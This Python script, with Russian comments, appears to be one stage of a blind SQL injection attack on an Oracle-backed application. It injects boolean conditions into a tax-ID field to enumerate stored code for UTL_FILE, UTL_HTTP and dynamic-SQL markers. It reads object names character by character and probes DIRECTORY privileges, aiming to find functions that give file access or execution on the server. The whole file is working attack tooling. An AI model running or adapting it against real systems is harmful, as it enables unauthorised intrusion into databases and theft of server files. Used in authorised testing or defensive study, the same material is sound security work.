"""Привилегированный код приложения: в каких объектах он лежит (F-14).

Доказано ранее: право EXECUTE на UTL_HTTP, UTL_FILE и DBMS_SCHEDULER у
сессии есть (гранты PUBLIC видны в ALL_TAB_PRIVS, имя функции разрешается
при разборе выражения). Прежний вывод отчёта «EXECUTE не выдан» был
артефактом нечитаемых проб.

Но из точки инъекции вызываются только ФУНКЦИИ: вызов происходит в
выражении SELECT. Поэтому важно не само наличие маркера в коде
приложения, а в каком объекте он лежит:

  * FUNCTION      — вызывается из инъекции напрямую: если функция читает
                    файл или выполняет динамический SQL, это прямой путь
                    к серверу;
  * PACKAGE BODY  — вызывается только через функцию пакета, но именно
                    там обычно лежит работа с файлами;
  * PROCEDURE     — из SELECT не вызывается.

Дополнительно проверяется, есть ли у сессии права на каталоги DIRECTORY:
владелец каталога имеет неявные права на свой объект, и тогда UTL_FILE
достаточен для чтения файлов каталога — если найдётся функция, которая
это делает.

Всё измеряется слепым каналом: условие подставляется в значение поля УНП,
ответ приложения различает истину и ложь.
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402
from jdbc_src import CODE_ORDER, log, read_expr  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'exec_ident7.json')

MARKERS = ['UTL_FILE', 'UTL_HTTP', 'EXECUTE IMM', 'ALTER SESSION']
TYPES = ['FUNCTION', 'PACKAGE BODY', 'PROCEDURE', 'TRIGGER']

# Права на каталоги: сессия — это учётная запись приложения, поэтому
# каталоги в её схеме принадлежат ей же, а права на чужие видны грантами.
CATALOG_PROBES = [
    ('сессия владеет каталогом DIRECTORY',
     "EXISTS(SELECT 1 FROM USER_OBJECTS WHERE OBJECT_TYPE='DIRECTORY')"),
    ('есть права READ на каталоги',
     "EXISTS(SELECT 1 FROM USER_TAB_PRIVS WHERE PRIVILEGE='READ'"
     " AND TABLE_TYPE='DIRECTORY')"),
    ('есть права WRITE на каталоги',
     "EXISTS(SELECT 1 FROM USER_TAB_PRIVS WHERE PRIVILEGE='WRITE'"
     " AND TABLE_TYPE='DIRECTORY')"),
    ('есть гранты PUBLIC на каталоги',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS WHERE TABLE_TYPE='DIRECTORY'"
     " AND GRANTEE='PUBLIC')"),
]


def fits(cond):
    return len(cond.encode('utf-8')) <= pa.MAX_PAYLOAD - pp.OVERHEAD['or']


def truth(cond):
    """Истина/ложь по условию; исключение — значит «не измерено»."""
    if not fits(cond):
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
        log('  исключение %s: %s' % (type(exc).__name__, str(exc)[:70]))
        return None


def read_min_name(marker, maxlen=40):
    """Имя объекта, в коде которого встречается маркер."""
    expr = ("(SELECT MIN(NAME) FROM USER_SOURCE WHERE INSTR(TEXT,'%s')!=0)"
            % marker)
    text, _chars = read_expr(expr, maxlen, CODE_ORDER, 'имя %s' % marker)
    return text.strip()


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Маркер найден в коде приложения — важно, в каком объекте он '
                 'лежит: из точки инъекции вызываются только функции. '
                 'Ложь и ошибка Oracle приложение отдаёт одинаково.'),
        'markers': {},
        'catalog': [],
    }

    def marker_probe(item):
        marker, otype = item
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE INSTR(TEXT,'%s')!=0"
                " AND TYPE='%s')" % (marker, otype))
        return marker, otype, truth(cond)

    items = [(m, t) for m in MARKERS for t in TYPES]
    with ThreadPoolExecutor(max_workers=4) as pool:
        for marker, otype, value in pool.map(marker_probe, items):
            state['markers'].setdefault(marker, {})[otype] = value
            log('%-14s %-13s %s' % (marker, otype, value))
            state['generatedAt'] = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())
            with open(OUT, 'w', encoding='utf-8') as fh:
                json.dump(state, fh, ensure_ascii=False, indent=1)

    state['owners'] = {}
    for marker in MARKERS:
        name = read_min_name(marker)
        state['owners'][marker] = name
        log('%-14s объект: %r' % (marker, name))
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in CATALOG_PROBES:
        value = truth(cond)
        state['catalog'].append({'probe': title, 'result': value})
        log('%-40s %s' % (title, value))
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    with open(OUT, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
